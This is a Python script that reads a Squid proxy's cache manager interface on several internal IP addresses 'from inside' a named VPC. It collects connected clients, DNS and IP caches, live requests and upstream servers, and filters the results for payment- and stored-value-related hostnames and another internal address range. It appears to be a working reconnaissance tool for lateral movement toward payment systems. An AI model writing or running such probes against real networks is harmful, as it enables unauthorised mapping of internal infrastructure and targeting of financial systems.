#!/usr/bin/env python3
# i32574: read thirdparty-internal-nlb Squid cache_object manager from inside thumbor.wb VPC
import socket, re, time, sys

IPS = ['10.31.169.148', '10.31.221.97', '10.31.242.36']
PRIMARY = '10.31.169.148'

def mgr(ip, what, timeout=8, maxread=600000):
    try:
        s = socket.create_connection((ip, 80), timeout=3)
        s.settimeout(timeout)
        s.sendall(('GET cache_object://localhost/%s HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' % what).encode())
        d = b''
        while True:
            x = s.recv(65536)
            if not x:
                break
            d += x
            if len(d) > maxread:
                break
        s.close()
        return d
    except Exception as e:
        return ('ERR %r' % e).encode()

def firstline(d):
    return d.split(b'\r\n', 1)[0][:80].decode('latin1', 'replace')

def body_of(d):
    i = d.find(b'\r\n\r\n')
    return (d[i + 4:] if i >= 0 else d).decode('utf8', 'replace')

def parse_clients(txt):
    out = []
    cur = None
    for line in txt.split('\n'):
        line = line.rstrip()
        m = re.match(r'Address:\s*(\S+)', line)
        if m:
            cur = {'ip': m.group(1), 'conns': 0, 'http': 0, 'dist': {}}
            out.append(cur)
            continue
        if cur is None:
            continue
        m = re.match(r'Currently established connections:\s*(\d+)', line)
        if m:
            cur['conns'] = int(m.group(1))
            continue
        m = re.match(r'\s*HTTP Requests\s+(\d+)', line)
        if m:
            cur['http'] = int(m.group(1))
            continue
        m = re.match(r'\s+(\S+)\s+(\d+)\s+(\d+)%', line)
        if m:
            cur['dist'][m.group(1)] = int(m.group(2))
    return out

def parse_active(txt):
    res = []
    for b in txt.split('Connection:'):
        m = re.search(r'remote:\s*([0-9.]+):\d+', b)
        u = re.search(r'uri[:\s]+([^\s]+)', b)
        lt = re.search(r'logType\s+(\S+)', b)
        if m:
            res.append((m.group(1), u.group(1) if u else '', lt.group(1) if lt else ''))
    return res

def parse_fqdn(txt):
    rows = []
    for line in txt.split('\n'):
        f = line.split()
        if len(f) >= 4 and re.match(r'^\d+\.\d+\.\d+\.\d+$', f[0]):
            rows.append((f[0], f[-1]))
    return rows

def main():
    print('== SQUID PROBE v1 t=%d' % int(time.time()), flush=True)

    # --- root menu on primary
    d = mgr(PRIMARY, '')
    t = body_of(d)
    print('MENU %s len=%d' % (firstline(d), len(t)), flush=True)
    print('MENU0:', ' | '.join([x.strip() for x in t.split('\n') if x.strip()][:20])[:600], flush=True)

    # --- all three: client_list (compact) + info head
    allclients = {}
    for ip in IPS:
        d = mgr(ip, 'client_list')
        t = body_of(d)
        cl = parse_clients(t)
        print('== CL %s %s n=%d' % (ip, firstline(d), len(cl)), flush=True)
        for c in cl:
            allclients.setdefault(c['ip'], c)
            if ip == PRIMARY:
                dist = ' '.join('%s=%d' % (k, v) for k, v in sorted(c['dist'].items(), key=lambda kv: -kv[1])[:3])
                print('  %s c=%d h=%d %s' % (c['ip'], c['conns'], c['http'], dist), flush=True)

    # --- fqdncache on primary
    d = mgr(PRIMARY, 'fqdncache', timeout=12)
    fx = body_of(d)
    rows = parse_fqdn(fx)
    print('== FQDN %s len=%d rows=%d' % (firstline(d), len(fx), len(rows)), flush=True)
    kv = [r for r in rows if any(k in r[1].lower() for k in ('storedvalue', 'svs', 'dxcrg', 'wbiprod', 'wbi', 'currys', 'smartpay'))]
    print('SV_ROWS=%d' % len(kv), flush=True)
    for r in kv[:40]:
        print('  SV %s %s' % (r[0], r[1]), flush=True)
    rev = [r for r in rows if '10.32.' in r[1] or 'ip-10-32' in r[1].lower() or '10-32-' in r[1]]
    print('REV_ROWS=%d' % len(rev), flush=True)
    for r in rev[:25]:
        print('  REV %s %s' % (r[0], r[1]), flush=True)

    # --- active_requests sampling (primary)
    agg = {}
    for rnd in range(8):
        d = mgr(PRIMARY, 'active_requests')
        t = body_of(d)
        if rnd == 0:
            print('== ACT %s len=%d sample0: %s' % (firstline(d), len(t), t[:300].replace('\n', ' | ')), flush=True)
        pa = parse_active(t)
        for (src, uri, lt) in pa:
            agg.setdefault((src, uri), 0)
            agg[(src, uri)] += 1
        time.sleep(2)
    print('ACT_PAIRS=%d' % len(agg), flush=True)
    # map ip -> names
    ipname = {}
    for (a, n) in rows:
        ipname.setdefault(a, n)
    for (src, uri), cnt in sorted(agg.items(), key=lambda kv: -kv[1])[:60]:
        dest = uri.split('/')[0]
        dip = dest.split(':')[0]
        nm = ipname.get(dip, '')
        if nm and '.' in nm.split('.')[-1]:
            pass
        print('  PAIR %s -> %s x%d %s' % (src, dest[:60], cnt, nm[:40]), flush=True)

    # --- ipcache sample (primary)
    d = mgr(PRIMARY, 'ipcache', timeout=10)
    t = body_of(d)
    print('== IPC %s len=%d' % (firstline(d), len(t)), flush=True)
    ip_rows = [l.strip() for l in t.split('\n') if 'storedvalue' in l.lower() or '65.82.130' in l]
    print('IPC_SV=%d' % len(ip_rows), flush=True)
    for l in ip_rows[:20]:
        print('  IPC %s' % l[:150], flush=True)

    # --- server_list sample
    d = mgr(PRIMARY, 'server_list', timeout=10)
    t = body_of(d)
    print('== SRV %s len=%d head=%s' % (firstline(d), len(t), t[:500].replace('\n', ' | ')), flush=True)

    print('DONE', flush=True)

if __name__ == '__main__':
    main()
